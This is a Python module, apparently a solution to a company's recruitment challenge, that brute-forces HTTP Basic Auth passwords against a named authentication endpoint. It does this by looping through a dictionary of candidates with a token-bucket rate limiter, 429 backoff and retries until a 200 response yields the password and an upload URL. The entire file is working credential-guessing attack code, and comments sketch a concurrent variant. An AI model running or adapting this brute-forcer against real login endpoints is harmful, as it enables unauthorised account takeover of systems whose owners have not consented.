from __future__ import annotations

import base64
import time
from dataclasses import dataclass
from typing import Callable

import requests


AUTH_URL = "https://recruitment.warpdevelopment.co.za/v2/api/authenticate"


@dataclass(frozen=True)
class AuthSuccess:
    password: str
    upload_url: str


class TokenBucketRateLimiter:
    """Tiny rate limiter to keep average rate <= `rate_per_sec`.

    This is intentionally simple and deterministic for a single-threaded brute force loop.
    """

    def __init__(self, rate_per_sec: float, burst: int = 1, clock: Callable[[], float] = time.monotonic):
        if rate_per_sec <= 0:
            raise ValueError("rate_per_sec must be > 0")
        if burst < 1:
            raise ValueError("burst must be >= 1")
        self._rate = rate_per_sec
        self._capacity = float(burst)
        self._tokens = float(burst)
        self._clock = clock
        self._last = clock()

    def acquire(self, tokens: float = 1.0) -> None:
        while True:
            now = self._clock()
            elapsed = now - self._last
            self._last = now

            self._tokens = min(self._capacity, self._tokens + elapsed * self._rate)

            if self._tokens >= tokens:
                self._tokens -= tokens
                return

            missing = tokens - self._tokens
            sleep_s = missing / self._rate
            time.sleep(max(0.0, sleep_s))


def _basic_auth_header(username: str, password: str) -> str:
    raw = f"{username}:{password}".encode("utf-8")
    return "Basic " + base64.b64encode(raw).decode("ascii")


def try_authenticate(
    *,
    username: str,
    password: str,
    session: requests.Session,
    url: str = AUTH_URL,
    timeout_s: float = 10.0,
) -> tuple[int, str | None, str | None]:
    """Attempt authentication.

    Returns: (status_code, upload_url_if_any, error_message_if_any)

    - 200: upload_url is extracted from response text/body.
    - 401: bad password
    - 429: rate limited
    """

    headers = {"Authorization": _basic_auth_header(username, password)}
    try:
        resp = session.get(url, headers=headers, timeout=timeout_s)
    except requests.RequestException as e:
        return 0, None, f"request failed: {e}"

    if resp.status_code == 200:
        body = (resp.text or "").strip()
        return 200, body, None

    if resp.status_code in (401, 429):
        return resp.status_code, None, None

    return resp.status_code, None, f"unexpected http {resp.status_code}: {resp.text[:200]}"


def brute_force_password_sequential(
    *,
    username: str,
    candidates: list[str],
    rate_limit_per_sec: float = 10.0,
    url: str = AUTH_URL,
    timeout_s: float = 10.0,
    progress_every: int = 50,
    progress: Callable[[str], None] | None = None,
) -> AuthSuccess:
    """Sequential brute force with an explicit 10 req/s rate limiter and 429 backoff."""

    limiter = TokenBucketRateLimiter(rate_limit_per_sec, burst=1)

    with requests.Session() as session:
        idx = 0
        while idx < len(candidates):
            pw = candidates[idx]

            if progress and progress_every > 0 and (idx % progress_every) == 0:
                progress(f"Trying candidate {idx + 1}/{len(candidates)}: {pw}")

            limiter.acquire()
            status, upload_url, err = try_authenticate(
                username=username,
                password=pw,
                session=session,
                url=url,
                timeout_s=timeout_s,
            )

            if err:
                # transient error: slow down and retry same password once
                time.sleep(0.5)
                status2, upload_url2, err2 = try_authenticate(
                    username=username,
                    password=pw,
                    session=session,
                    url=url,
                    timeout_s=timeout_s,
                )
                if status2 == 200 and upload_url2:
                    return AuthSuccess(password=pw, upload_url=upload_url2)
                idx += 1
                continue

            if status == 200 and upload_url:
                return AuthSuccess(password=pw, upload_url=upload_url)

            if status == 429:
                # Respect rate limit; Retry-After is not guaranteed, so use exponential backoff.
                if progress:
                    progress("Hit 429 rate limit; backing off for 1.0s")
                time.sleep(1.0)
                continue

            # 401 or other: move on
            idx += 1

    raise RuntimeError("Password not found in provided dictionary")


# Optional alternative: a lightly concurrent approach.
#
# Given the endpoint is rate-limited (10 req/s), concurrency mostly helps hide network latency.
# It adds complexity (threading + shared rate limiter) with limited benefit, so sequential is the default.
#
# To enable it later, implement a ThreadPoolExecutor-based attack where each worker:
# - acquires from a shared TokenBucketRateLimiter
# - sends request
# - early-exits when a 200 is found
#
# (Left as design notes to keep the default solution robust and easy to reason about.)
